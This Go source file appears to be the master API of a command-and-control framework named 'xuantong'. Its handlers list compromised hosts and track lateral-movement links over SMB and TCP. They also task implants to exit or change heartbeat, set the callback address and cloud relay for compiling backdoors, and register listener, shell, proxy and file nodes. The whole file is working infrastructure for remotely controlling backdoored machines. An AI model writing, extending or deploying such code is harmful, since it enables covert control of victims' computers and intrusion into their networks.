package api

import (
	"context"
	"errors"
	"net"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	grpcstatus "google.golang.org/grpc/status"

	"xuantong/internal/master/registry"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// hostBrief 是主机摘要：会话树与详情横幅里的父级/根只需要这几个字段，
// 避免把完整的 hostView 套娃进 children 造成体积与字段歧义。
type hostBrief struct {
	Id       string `json:"id"`
	Hostname string `json:"hostname"`
	LocalIp  string `json:"local_ip"`
	Username string `json:"username"`
	OsType   string `json:"os_type"`
	Online   bool   `json:"online"`
	Depth    int32  `json:"depth"`
}

// hostLateralLink 是挂在一台内网主机上的链路摘要（不含任何密钥）。
type hostLateralLink struct {
	LinkId     string `json:"link_id"`
	Technique  string `json:"technique"`
	Transport  string `json:"transport"`
	Direction  string `json:"direction"`
	State      string `json:"state"`
	ParentAddr string `json:"parent_addr"`
	LeafAddr   string `json:"leaf_addr"`
	TargetAddr string `json:"target_addr"`
	LastError  string `json:"last_error"`
	CreatedAt  int64  `json:"created_at"`
	UpdatedAt  int64  `json:"updated_at"`
}

// hostView 是主机信息对前端的呈现形式。
// 字段名与旧版 model.HostInfo 一致（前端无需改动），额外带 worker 说明归属节点。
type hostView struct {
	Id             string `json:"id"`
	Hostname       string `json:"hostname"`
	Username       string `json:"username"`
	OsVersion      string `json:"os_version"`
	OsType         string `json:"os_type"`
	Cpu            string `json:"cpu"`
	LocalIp        string `json:"local_ip"`
	RemoteIp       string `json:"remote_ip"`
	CodeType       string `json:"code_type"`
	SleepTime      string `json:"sleep_time"`
	AliveTime      int64  `json:"alive_time"`
	Remark         string `json:"remark"`
	CurrentProcess string `json:"current_process"`
	Caps           string `json:"caps"`     // 后门任务能力（逗号分隔）
	Online         bool   `json:"online"`   // 由 worker 按最近心跳 + jitter 余量计算
	Worker         string `json:"worker"`   // 归属 http_bind_worker（前端按节点分组/过滤）
	Endpoint       string `json:"endpoint"` // 兼容旧前端字段名，值同 worker
	// Entry 是入口分类：direct（直连回连）或 lateral（经父级横向链路接入）。
	// additive 字段；旧前端忽略。
	Entry string `json:"entry"`
	// EntryAddr 是链路目标地址（SMB 取 UNC 主机、TCP 取 host:port）。内网主机
	// 的 local_ip 可能未知，前端用它在列表/拓扑上标识目标；直连主机为空。
	EntryAddr string `json:"entry_addr,omitempty"`
	// LateralParent / LateralRoot 是会话树与详情横幅的父级/根摘要（尽力填充；
	// 链路明细不可用时可能为空）。
	LateralParent *hostBrief `json:"lateral_parent,omitempty"`
	LateralRoot   *hostBrief `json:"lateral_root,omitempty"`
	// LateralLink 是链路摘要（技术、传输、方向、状态等；不含密钥）。
	LateralLink *hostLateralLink `json:"lateral_link,omitempty"`
	// Lateral 是内网主机的横向链路元数据（直连主机为空）：link_id / parent /
	// root / depth / transport / direction / state。前端据此显示「本机为内网
	// 主机」并把主机挂到拓扑图上。
	Lateral *pb.LateralInfo `json:"lateral,omitempty"`
}

// listenerWorkerName 解析请求要操作的监听器节点名：
// 显式 ?worker= 优先，否则用台账里最早添加的一个（无则返回空）。
func (h *Handler) listenerWorkerName(c *gin.Context) string {
	if name := c.Query("worker"); name != "" {
		return name
	}
	if name := c.Query("endpoint"); name != "" {
		return name // 旧前端字段名兼容
	}
	if w, err := h.Registry.Default(registry.KindListener); err == nil {
		return w.Name
	}
	return ""
}

// fileWorkerQuery 解析请求要操作的文件 worker 名（?fileworker=，兼容旧字段 ?resource=）。
func fileWorkerQuery(c *gin.Context) string {
	if name := c.Query("fileworker"); name != "" {
		return name
	}
	return c.Query("resource")
}

// errNoWorker 表示请求所需类型的 worker 尚未添加。
var errNoWorker = errors.New("尚无已添加的监听器节点")

// 主机列表分页的边界（与节点侧 internal/httpworker/rpcserver 的取值一致）。
const (
	defaultHostPageSize = 20
	maxHostPageSize     = 200
)

// hostQuery 是主机列表的分页与过滤条件。
type hostQuery struct {
	Page     int
	PageSize int
	Keyword  string
	Status   string
	// Via 是入口类型过滤：空/all 不过滤，direct 只看直连主机，lateral 只看
	// 经横向链路接入的内网主机。平铺路径在 Via 非空时改为全量列举 + master
	// 侧过滤分页（节点侧分页方法没有入口维度）。
	Via string
}

// hostPage 是主机列表的一页与统计。
type hostPage struct {
	Hosts    []hostView
	Total    int64 // 命中（关键字 + 状态）条数：分页器总数
	All      int64 // 关键字过滤后的条数：统计条「台主机」
	Online   int64 // 关键字过滤后的在线台数
	Offline  int64 // 关键字过滤后的离线台数
	Page     int
	PageSize int
}

// parseHostQuery 从查询串解析分页与过滤条件。
func parseHostQuery(c *gin.Context) hostQuery {
	q := hostQuery{Page: 1, PageSize: defaultHostPageSize}
	if v, err := strconv.Atoi(c.Query("page")); err == nil && v > 0 {
		q.Page = v
	}
	if v, err := strconv.Atoi(c.Query("page_size")); err == nil && v > 0 {
		q.PageSize = v
	}
	if q.PageSize > maxHostPageSize {
		q.PageSize = maxHostPageSize
	}
	q.Keyword = strings.TrimSpace(c.Query("keyword"))
	q.Status = strings.TrimSpace(c.Query("status"))
	q.Via = strings.TrimSpace(c.Query("via"))
	if q.Via != "direct" && q.Via != "lateral" {
		q.Via = ""
	}
	return q
}

// collectHosts 列出指定 http_bind_worker 节点上的主机（按页），并顺带刷新 host 归属缓存。
//
// 优先走节点侧的分页方法；旧节点回 UNIMPLEMENTED 时降级为整表列举 + 本地分页。
// 探测可选方法失败不写节点台账离线原因（见 Registry.CallListenerOptional）。
func (h *Handler) collectHosts(worker string, q hostQuery) (hostPage, error) {
	if worker == "" {
		return hostPage{}, errNoWorker
	}
	ctx, cancel := context.WithTimeout(context.Background(), h.rpcTimeout())
	defer cancel()

	// 入口类型筛选没有节点侧分页维度：整表列举后在 master 侧过滤分页。
	// 只在操作员显式筛选时走这条路径，默认分页语义保持不变。
	if q.Via != "" {
		return h.collectHostsFallback(ctx, worker, q)
	}

	var rsp *pb.ListHostsRsp
	err := h.Registry.CallListenerOptional(ctx, worker, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.ListHostsPaged(ctx, &pb.ListHostsReq{
			Limit:   int64(q.PageSize),
			Offset:  int64((q.Page - 1) * q.PageSize),
			Keyword: q.Keyword,
			Status:  q.Status,
		})
		return callErr
	})
	if err == nil {
		out := hostPage{
			Total: rsp.GetTotal(), All: rsp.GetAll(),
			Online: rsp.GetOnline(), Offline: rsp.GetOffline(),
			Page: q.Page, PageSize: q.PageSize,
		}
		for _, m := range rsp.GetHosts() {
			h.Registry.RememberHost(m.Id, worker)
			out.Hosts = append(out.Hosts, toHostView(m, worker))
		}
		return out, nil
	}
	if grpcstatus.Code(err) != codes.Unimplemented {
		return hostPage{}, err
	}
	return h.collectHostsFallback(ctx, worker, q)
}

// collectHostsFallback 是旧节点（未实现分页方法）的降级路径：整表列举后在
// master 侧本地过滤与分页。
//
// 状态过滤 MUST 用节点返回的 online 布尔值——节点侧的判定才是权威的，
// master 不重算（重算需要节点的内存会话状态，master 拿不到）。
func (h *Handler) collectHostsFallback(ctx context.Context, worker string, q hostQuery) (hostPage, error) {
	var list *pb.HostList
	err := h.Registry.CallListener(ctx, worker, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		list, callErr = client.ListHosts(ctx, &pb.Empty{})
		return callErr
	})
	if err != nil {
		return hostPage{}, err
	}
	all := list.GetHosts()
	// 与节点侧一致：最近心跳倒序。
	sort.SliceStable(all, func(i, j int) bool { return all[i].GetAliveTime() > all[j].GetAliveTime() })

	filtered := make([]*pb.HostInfoMsg, 0, len(all))
	for _, m := range all {
		if matchHostKeyword(m, q.Keyword) && matchHostVia(m, q.Via) {
			filtered = append(filtered, m)
		}
	}
	var online int64
	matched := make([]*pb.HostInfoMsg, 0, len(filtered))
	for _, m := range filtered {
		if m.GetOnline() {
			online++
		}
		if matchHostStatus(m, q.Status) {
			matched = append(matched, m)
		}
	}
	out := hostPage{
		Total: int64(len(matched)), All: int64(len(filtered)),
		Online: online, Offline: int64(len(filtered)) - online,
		Page: q.Page, PageSize: q.PageSize,
	}
	offset := (q.Page - 1) * q.PageSize
	if offset >= len(matched) {
		return out, nil
	}
	end := offset + q.PageSize
	if end > len(matched) {
		end = len(matched)
	}
	for _, m := range matched[offset:end] {
		h.Registry.RememberHost(m.Id, worker)
		out.Hosts = append(out.Hosts, toHostView(m, worker))
	}
	return out, nil
}

// matchHostKeyword 判断主机是否命中关键字。
//
// 字段范围与节点侧的 SQL LIKE 保持一致（本地 IP、出口 IP、主机名、账户、备注），
// 大小写不敏感。
func matchHostKeyword(m *pb.HostInfoMsg, keyword string) bool {
	if keyword == "" {
		return true
	}
	k := strings.ToLower(keyword)
	for _, field := range []string{
		m.GetLocalIp(), m.GetRemoteIp(), m.GetHostname(), m.GetUsername(), m.GetRemark(),
	} {
		if strings.Contains(strings.ToLower(field), k) {
			return true
		}
	}
	return false
}

// matchHostStatus 判断主机是否命中状态过滤（在线判定以节点返回的布尔值为准）。
func matchHostStatus(m *pb.HostInfoMsg, status string) bool {
	switch status {
	case "online":
		return m.GetOnline()
	case "offline":
		return !m.GetOnline()
	default:
		return true
	}
}

// hostIsLateral 判断主机是否经横向链路接入：只看节点侧下发的 lateral 元数据，
// 不以「有没有链路记录」推断（旧节点没有链路方法时照样能识别内网主机）。
func hostIsLateral(m *pb.HostInfoMsg) bool {
	lat := m.GetLateral()
	return lat != nil && strings.TrimSpace(lat.GetLinkId()) != ""
}

// matchHostVia 判断主机是否命中入口类型过滤（空表示不过滤）。
func matchHostVia(m *pb.HostInfoMsg, via string) bool {
	switch via {
	case "direct":
		return !hostIsLateral(m)
	case "lateral":
		return hostIsLateral(m)
	default:
		return true
	}
}

func toHostView(m *pb.HostInfoMsg, worker string) hostView {
	view := hostView{
		Id: m.Id, Hostname: m.Hostname, Username: m.Username,
		OsVersion: m.OsVersion, OsType: m.OsType, Cpu: m.Cpu,
		LocalIp: m.LocalIp, RemoteIp: m.RemoteIp, CodeType: m.CodeType,
		SleepTime: m.SleepTime, AliveTime: m.AliveTime, Remark: m.Remark,
		CurrentProcess: m.CurrentProcess, Caps: m.Caps, Online: m.Online,
		Worker: worker, Endpoint: worker,
		Lateral: m.GetLateral(),
		Entry:   "direct",
	}
	if hostIsLateral(m) {
		view.Entry = "lateral"
		// 平铺路径不额外查链路：bind 方向的目标地址可从 lateral.parent_addr
		// 推导；reverse 的目标地址只在链路记录里，留空由会话树补齐。
		if lat := m.GetLateral(); strings.EqualFold(lat.GetDirection(), "bind") {
			view.EntryAddr = lateralTargetHost(lat.GetParentAddr(), lat.GetTransport())
		}
	}
	return view
}

// hostBriefOf 生成主机摘要（深度取节点侧横向元数据）。
func hostBriefOf(m *pb.HostInfoMsg) *hostBrief {
	if m == nil {
		return nil
	}
	brief := &hostBrief{
		Id: m.GetId(), Hostname: m.GetHostname(), LocalIp: m.GetLocalIp(),
		Username: m.GetUsername(), OsType: m.GetOsType(), Online: m.GetOnline(),
	}
	if lat := m.GetLateral(); lat != nil {
		brief.Depth = lat.GetDepth()
	}
	return brief
}

// toHostLateralLink 把节点侧链路记录转成控制台摘要（不含密钥）。
func toHostLateralLink(m *pb.LateralLinkMsg) *hostLateralLink {
	if m == nil {
		return nil
	}
	return &hostLateralLink{
		LinkId: m.GetLinkId(), Technique: m.GetTechnique(), Transport: m.GetTransport(),
		Direction: m.GetDirection(), State: m.GetState(), ParentAddr: m.GetParentAddr(),
		LeafAddr: m.GetLeafAddr(), TargetAddr: lateralTargetAddr(m), LastError: m.GetLastError(),
		CreatedAt: m.GetCreatedAt(), UpdatedAt: m.GetUpdatedAt(),
	}
}

// lateralTargetHost 从链路地址里解析目标主机：
//   - SMB：`\\host\pipe\name` → host；`\\.\pipe\name` → 空
//   - TCP：`host:port` 原样保留；`host` 原样；`:port` → 空
func lateralTargetHost(addr, transport string) string {
	addr = strings.TrimSpace(addr)
	if addr == "" {
		return ""
	}
	if strings.EqualFold(transport, "smb") {
		host := strings.TrimPrefix(addr, `\\`)
		if i := strings.IndexByte(host, '\\'); i >= 0 {
			host = host[:i]
		}
		if host == "." || host == "" {
			return ""
		}
		return host
	}
	if strings.HasPrefix(addr, ":") {
		return ""
	}
	return addr
}

// lateralTargetAddr 返回一条链路的目标地址（bind 取父级侧地址，reverse 取叶子侧地址）。
func lateralTargetAddr(link *pb.LateralLinkMsg) string {
	if link == nil {
		return ""
	}
	addr := link.GetParentAddr()
	if strings.EqualFold(link.GetDirection(), "reverse") {
		addr = link.GetLeafAddr()
	}
	return lateralTargetHost(addr, link.GetTransport())
}

// HostList 返回所选 http_bind_worker 节点上的主机（旧 /c2/gethostinfo，新增 ?worker=）。
//
// 支持分页与过滤：?page=（页码，从 1 起）、?page_size=（每页条数，上限 200）、
// ?keyword=（模糊匹配 IP / 主机名 / 账户 / 备注）、?status=（online / offline）。
//
// 响应在保持 data 为主机数组的前提下，追加分页与统计字段：
// total（命中条数，分页器用）、all（台主机数）、online / offline（在线离线台数）。
func (h *Handler) HostList(c *gin.Context) {
	q := parseHostQuery(c)
	worker := h.listenerWorkerName(c)
	res, err := h.collectHosts(worker, q)
	if err != nil {
		h.log(c.FullPath(), "获取主机列表失败！"+err.Error())
		failJSON(c, 500, "获取主机列表失败："+err.Error())
		return
	}
	hosts := res.Hosts
	if hosts == nil {
		hosts = []hostView{}
	}
	// 平铺视图不改变分页语义，但内网主机仍应展示父级名与技术；只有页内存在
	// 内网主机时才做一次补充查询（ListHosts + 可选 ListLateralLinks）。
	if worker != "" && hostViewsHaveLateral(hosts) {
		enrichCtx, enrichCancel := context.WithTimeout(context.Background(), 8*time.Second)
		pointers := make([]*hostView, len(hosts))
		for i := range hosts {
			pointers[i] = &hosts[i]
		}
		h.enrichHostViews(enrichCtx, worker, pointers)
		enrichCancel()
	}
	c.JSON(200, gin.H{
		"code": 200, "message": "获取数据成功！", "data": hosts,
		"total": res.Total, "all": res.All,
		"online": res.Online, "offline": res.Offline,
		"page": res.Page, "page_size": res.PageSize,
	})
}

// HostByID 返回单台主机信息（旧 /c2/gethostinfobyid）。
// 前端拿到的仍是数组（与旧版一致）。
func (h *Handler) HostByID(c *gin.Context) {
	var params struct {
		Id string `json:"id"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	worker, err := h.Registry.Locate(ctx, params.Id)
	if err != nil {
		if errors.Is(err, registry.ErrHostNotFound) {
			failJSON(c, 400, "主机不存在")
			return
		}
		c.JSON(200, gin.H{"code": 500, "message": "获取数据失败！", "data": ""})
		return
	}
	var info *pb.HostInfoMsg
	err = h.Registry.CallListener(ctx, worker, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		info, err = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: params.Id})
		return err
	})
	if err != nil {
		if grpcstatus.Code(err) == codes.NotFound {
			// 归属映射可能过期（主机已移除或换了节点）：清掉它，下次按扫描重新定位。
			h.Registry.ForgetHost(params.Id)
			failJSON(c, 400, "主机不存在")
			return
		}
		h.log(c.FullPath(), "获取数据错误！"+err.Error())
		c.JSON(200, gin.H{"code": 500, "message": "获取数据失败！", "data": ""})
		return
	}
	if !registry.HostInfoMatches(info, params.Id) {
		// 节点正常应答但没有这台主机（SDK 约定回空消息 + nil error）：不能渲染
		// 一条空主机记录，按业务错误回报并清掉可能过期的归属映射。
		h.Registry.ForgetHost(params.Id)
		failJSON(c, 400, "主机不存在")
		return
	}
	view := toHostView(info, worker)
	if info != nil && hostIsLateral(info) {
		enrichCtx, enrichCancel := context.WithTimeout(context.Background(), 8*time.Second)
		h.enrichHostViews(enrichCtx, worker, []*hostView{&view})
		enrichCancel()
	}
	c.JSON(200, gin.H{"code": 200, "message": "获取数据成功！", "data": []hostView{view}})
}

// hostViewsHaveLateral 判断一页主机里是否有内网主机（决定是否补链路明细）。
func hostViewsHaveLateral(views []hostView) bool {
	for i := range views {
		if views[i].Entry == "lateral" {
			return true
		}
	}
	return false
}

// enrichHostViews 为内网主机补齐父级/根/链路摘要（尽力而为，不改变分页与统计）。
//
// 数据来源仍是节点既有方法：ListHosts + 可选 ListLateralLinks。补充查询走
// Quiet 路径（失败不改节点在线判定）。父级不在节点主机集合里时留空，由前端
// 用 ID/入口地址回退；链路记录缺失时技术显示为未知，但不影响主机展示。
func (h *Handler) enrichHostViews(ctx context.Context, worker string, views []*hostView) {
	if worker == "" || len(views) == 0 {
		return
	}
	var links *pb.LateralLinkList
	_ = h.Registry.CallListenerQuiet(ctx, worker, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		links, callErr = client.ListLateralLinks(ctx, &pb.ListLateralLinksReq{})
		return callErr
	})
	byLink := map[string]*pb.LateralLinkMsg{}
	if links != nil {
		for _, link := range links.GetLinks() {
			if link != nil && link.GetLinkId() != "" {
				byLink[link.GetLinkId()] = link
			}
		}
	}

	var hosts *pb.HostList
	byID := map[string]*pb.HostInfoMsg{}
	if err := h.Registry.CallListenerQuiet(ctx, worker, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		hosts, callErr = client.ListHosts(ctx, &pb.Empty{})
		return callErr
	}); err == nil && hosts != nil {
		for _, m := range hosts.GetHosts() {
			if m != nil {
				byID[m.GetId()] = m
			}
		}
	}

	for _, view := range views {
		if view == nil || view.Lateral == nil {
			continue
		}
		lat := view.Lateral
		if parent := byID[lat.GetParentHostId()]; parent != nil {
			view.LateralParent = hostBriefOf(parent)
		}
		if root := byID[lat.GetRootHostId()]; root != nil {
			view.LateralRoot = hostBriefOf(root)
		}
		if link := byLink[lat.GetLinkId()]; link != nil {
			view.LateralLink = toHostLateralLink(link)
			view.EntryAddr = lateralTargetAddr(link)
		}
		if view.EntryAddr == "" && strings.EqualFold(lat.GetDirection(), "bind") {
			view.EntryAddr = lateralTargetHost(lat.GetParentAddr(), lat.GetTransport())
		}
	}
}

// HostExit 让主机下线（旧 /c2/hostexit）。
func (h *Handler) HostExit(c *gin.Context) {
	var params struct {
		Id string `json:"id"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	h.task(c, params.Id, "0x001", "")
}

// HostSetTime 修改主机心跳间隔（旧 /c2/settime）。
func (h *Handler) HostSetTime(c *gin.Context) {
	var params struct {
		Id   string `json:"id"`
		Time string `json:"time"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" || params.Time == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	// 心跳最小 1 秒
	sec, err := time.ParseDuration(params.Time + "s")
	if err != nil || sec < time.Second {
		params.Time = "1"
	}
	h.task(c, params.Id, "0x002", params.Time)
}

// HostRemark 设置主机备注（旧 /c2/setremark）。
// 备注写 worker 侧的主机库，任务日志一并记录，与旧版行为一致。
func (h *Handler) HostRemark(c *gin.Context) {
	var params struct {
		Id     string `json:"id"`
		Remark string `json:"remark"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" || params.Remark == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	var ack *pb.Ack
	err := h.callHost(ctx, params.Id, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		ack, err = client.SetHostRemark(ctx, &pb.SetHostRemarkReq{HostId: params.Id, Remark: params.Remark})
		return err
	})
	if err != nil || !ack.Ok {
		h.log(c.FullPath(), "更新备注失败！")
		failJSON(c, 500, "更新失败！")
		return
	}
	okJSON(c, "更新成功！")
}

// HostRemove 移除主机及其任务与目录缓存（旧 /c2/hostremove）。
func (h *Handler) HostRemove(c *gin.Context) {
	var params struct {
		Id string `json:"id"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	var ack *pb.Ack
	err := h.callHost(ctx, params.Id, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		ack, err = client.RemoveHost(ctx, &pb.HostIdReq{HostId: params.Id})
		return err
	})
	if err != nil || !ack.Ok {
		// 归属未知时也允许清理缓存，避免删不掉
		h.Registry.ForgetHost(params.Id)
		okJSON(c, "主机移除成功！")
		return
	}
	h.Registry.ForgetHost(params.Id)
	okJSON(c, "主机移除成功！")
}

// ServerAddr 返回生成后门用的回连地址（旧 /c2/getserverip）。
// 数据来自所选监听器节点通过 GetStatus 自述的 meta_json。
func (h *Handler) ServerAddr(c *gin.Context) {
	addr := map[string]string{"server_addr": "", "server_port": "", "server_route": "", "server_is_ssl": "false"}
	meta, err := h.Registry.ListenerMetaOf(h.listenerWorkerName(c))
	if err == nil && meta.PublicAddr != "" {
		addr["server_addr"], addr["server_port"] = splitHostPort(meta.PublicAddr)
	}
	c.JSON(200, gin.H{"code": 200, "data": addr})
}

// ModServerAddr 修改后门的回连公网地址（旧 /c2/modserverip）。
// 回连地址属于 http_bind_worker，改的是它的运行时配置（并同步后续编译）。
func (h *Handler) ModServerAddr(c *gin.Context) {
	var params struct {
		Ip    string `json:"ip"`
		IsSSL string `json:"is_ssl"`
		Port  string `json:"port"`
		Route string `json:"route"`
	}
	c.ShouldBindJSON(&params)
	if params.Ip == "" || params.Port == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	name := h.listenerWorkerName(c)
	if name == "" {
		failJSON(c, 500, "尚无已添加的监听器节点")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	var ack *pb.Ack
	err := h.Registry.CallListener(ctx, name, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		ack, err = client.ModConfig(ctx, &pb.ModConfigReq{PublicAddr: params.Ip + ":" + params.Port})
		return err
	})
	if err != nil || !ack.Ok {
		h.log(c.FullPath(), "修改回连地址失败！")
		failJSON(c, 500, "设置失败！")
		return
	}
	okJSON(c, "设置成功！")
}

// GetYunFunc 返回云函数回连地址（旧 /c2/getyunfunc）。
func (h *Handler) GetYunFunc(c *gin.Context) {
	c.JSON(200, gin.H{"code": 200, "message": "获取成功！", "data": h.Cfg.Master.BaiduYun})
}

// UpdateYunFunc 修改云函数回连地址（旧 /c2/updateyunfunc）。
// 该地址在编译后门时随生成请求下发，重启前对新编译木马生效。
func (h *Handler) UpdateYunFunc(c *gin.Context) {
	var params struct {
		Yun string `json:"yun"`
	}
	c.ShouldBindJSON(&params)
	h.Cfg.Master.BaiduYun = params.Yun
	okJSON(c, "修改成功！")
}

// ---------- worker 台账 ----------

// WorkerList 列出 worker 台账（纯库数据，零 RPC，秒回）。
// 前端节点列表用它；节点死活由 WorkerProbe 按需探活。
func (h *Handler) WorkerList(c *gin.Context) {
	h.workerList(c, c.Query("kind"))
}

// EndpointList / ResourceList 是旧前端路径的兼容包装（getendpoints/getresources）。
func (h *Handler) EndpointList(c *gin.Context) { h.workerList(c, registry.KindListener) }

// ResourceList 列文件管理节点（旧前端文件 worker 下拉的数据源）。
func (h *Handler) ResourceList(c *gin.Context) { h.workerList(c, registry.KindFile) }

func (h *Handler) workerList(c *gin.Context, kind string) {
	list := h.Registry.List(kind)
	out := make([]gin.H, 0, len(list))
	for _, w := range list {
		detail := w.DetailJSON
		if strings.TrimSpace(detail) == "" {
			detail = "{}"
		}
		item := gin.H{
			"name": w.Name, "kind": w.Kind, "addr": w.Addr,
			"version": w.Version, "spec": w.Spec,
			"last_seen": w.LastSeen, "last_error": w.LastError,
			"remark": w.Remark, "online": w.LastError == "",
			"detail_json": detail,
			// 能力清单来源：reported = 节点自述（已校验落库），builtin = 旧节点/
			// 非法清单回落该类型内置缺省。前端与排查据此区分「节点没声明」与
			// 「声明了但被裁剪」。
			"capability_source": capabilitySource(w.CapabilityJSON),
			"capability_ops":    capabilityOpIDs(h.Registry.EffectiveCapability(w.Kind, w.Name)),
		}
		if w.Kind == registry.KindFile {
			meta := workersdk.ParseFileMeta(w.MetaJSON)
			item["public_addr_api"] = meta.PublicAddrAPI
			item["public_addr_beacon"] = meta.PublicAddrBeacon
			// 节点自述的行为特征（如 dp_key_v1）：控制台与 MCP 据此判断
			// 数据面会话密钥是否可用，未声明即走存量共享密钥通道。
			item["features"] = meta.Features
		}
		if w.Kind == registry.KindListener {
			meta := workersdk.ParseHttpMeta(w.MetaJSON)
			item["public_addr"] = meta.PublicAddr
			// 节点自述的行为特征：前端据此决定是否显示对应入口。
			item["features"] = meta.Features
		}
		if w.Kind == registry.KindPty {
			meta := workersdk.ParsePtyMeta(w.MetaJSON)
			item["public_addr"] = meta.PublicAddr
			item["route_path"] = meta.RoutePath
			// dp_key_v1：终端节点支持会话密钥模式（0xB3 第 2 段 32 位十六进制）。
			item["features"] = meta.Features
		}
		if w.Kind == registry.KindNc {
			meta := workersdk.ParseNcMeta(w.MetaJSON)
			item["public_addr"] = meta.PublicAddr
			item["route_path"] = meta.RoutePath
			item["shell_ports"] = meta.ShellPorts
		}
		if w.Kind == registry.KindProxy {
			meta := workersdk.ParseProxyMeta(w.MetaJSON)
			item["public_addr"] = meta.PublicAddr
			item["route_path"] = meta.RoutePath
			item["forward_bind"] = meta.ForwardBind
			item["forward_public_host"] = meta.ForwardPublicHost
			item["port_min"] = meta.PortMin
			item["port_max"] = meta.PortMax
		}
		out = append(out, item)
	}
	c.JSON(200, gin.H{"code": 200, "message": "获取数据成功！", "data": out})
}

// capabilitySource 返回台账能力清单的来源：reported = 节点自述（已校验落库），
// builtin = 未自述或自述非法，展示与工具组装回落该类型的内置缺省清单。
func capabilitySource(capabilityJSON string) string {
	if strings.TrimSpace(capabilityJSON) != "" {
		return "reported"
	}
	return "builtin"
}

// capabilityOpIDs 提取有效能力清单里的操作 id（保持清单声明顺序）。
func capabilityOpIDs(m *workersdk.CapabilityManifest) []string {
	if m == nil {
		return []string{}
	}
	ids := make([]string, 0, len(m.Operations))
	for i := range m.Operations {
		ids = append(ids, m.Operations[i].ID)
	}
	return ids
}

// WorkerAdd 添加节点（仅管理员）：入参只有 IP、端口与 16 位接入密钥。
//
// 节点准入由接入密钥承担：master 现场拨号用该密钥调 GetStatus，
// 密钥不对时节点 fail-closed 拒绝，master 直接拒绝添加、不建台账。
func (h *Handler) WorkerAdd(c *gin.Context) {
	if !h.requirePerm(c, PermWorkerDanger) {
		return
	}
	var params struct {
		IP     string `json:"ip"`
		Port   int    `json:"port"`
		Key    string `json:"key"`
		Remark string `json:"remark"`
	}
	c.ShouldBindJSON(&params)

	ip := strings.TrimSpace(params.IP)
	key := strings.TrimSpace(params.Key)
	switch {
	case ip == "":
		failJSON(c, 400, "节点 IP 不能为空！")
		return
	case params.Port < 1 || params.Port > 65535:
		failJSON(c, 400, "端口非法！")
		return
	case len(key) != 16:
		failJSON(c, 400, "接入密钥必须为 16 位！")
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(params.Port))

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	res, err := h.Registry.Discover(ctx, addr, key)
	if err != nil {
		h.log(c.FullPath(), "添加节点失败！"+addr+"："+err.Error())
		failJSON(c, 500, err.Error())
		return
	}
	st, kind := res.Status, res.Kind
	// 能力清单与节点自述信息同一次写入：校验失败由 AddNode 回落内置缺省并记系统日志。
	if err := h.Registry.AddNode(kind, st.Name, addr, key, st.MetaJson, st.DetailJson,
		st.Version, st.Spec, st.CapabilityJson, params.Remark); err != nil {
		h.log(c.FullPath(), "添加节点失败！"+addr+"："+err.Error())
		failJSON(c, 500, "保存节点失败："+err.Error())
		return
	}
	h.log(c.FullPath(), "添加节点 "+st.Name+"（"+kind+"）"+addr)
	c.JSON(200, gin.H{"code": 200, "message": "添加成功！", "data": gin.H{
		"name": st.Name, "kind": kind, "addr": addr, "spec": st.Spec,
		"version": st.Version, "meta": st.MetaJson,
	}})
}

// WorkerProbe 按需探活一个 worker（点击节点时调用），返回实时状态并写回台账。
func (h *Handler) WorkerProbe(c *gin.Context) {
	var params struct {
		Kind string `json:"kind"`
		Name string `json:"name"`
	}
	c.ShouldBindJSON(&params)
	if params.Kind == "" || params.Name == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()

	var st *pb.WorkerStatus
	var err error
	switch params.Kind {
	case registry.KindListener:
		st, err = h.Registry.ProbeListener(ctx, params.Name)
	case registry.KindPty:
		st, err = h.Registry.ProbePty(ctx, params.Name)
	case registry.KindFile:
		st, err = h.Registry.ProbeFile(ctx, params.Name)
	case registry.KindNc:
		st, err = h.Registry.ProbeNc(ctx, params.Name)
	case registry.KindProxy:
		st, err = h.Registry.ProbeProxy(ctx, params.Name)
	default:
		failJSON(c, 400, "未知的节点类型")
		return
	}
	if err != nil {
		failJSON(c, 500, "节点不可达："+err.Error())
		return
	}
	c.JSON(200, gin.H{"code": 200, "message": "节点在线", "data": gin.H{
		"name": st.Name, "kind": st.Kind, "spec": st.Spec, "version": st.Version,
		"host_count": st.HostCount, "task_count": st.TaskCount,
		"uptime_seconds": st.UptimeSeconds, "detail": st.DetailJson,
	}})
}

// WorkerRemove 从台账移除一个 worker（仅管理员；不通知对端，对端重启也不会自动回册）。
func (h *Handler) WorkerRemove(c *gin.Context) {
	if !h.requirePerm(c, PermWorkerDanger) {
		return
	}
	var params struct {
		Kind string `json:"kind"`
		Name string `json:"name"`
	}
	c.ShouldBindJSON(&params)
	if params.Kind == "" || params.Name == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	if err := h.Registry.Delete(params.Kind, params.Name); err != nil {
		failJSON(c, 500, "移除失败！")
		return
	}
	okJSON(c, "移除成功！")
}

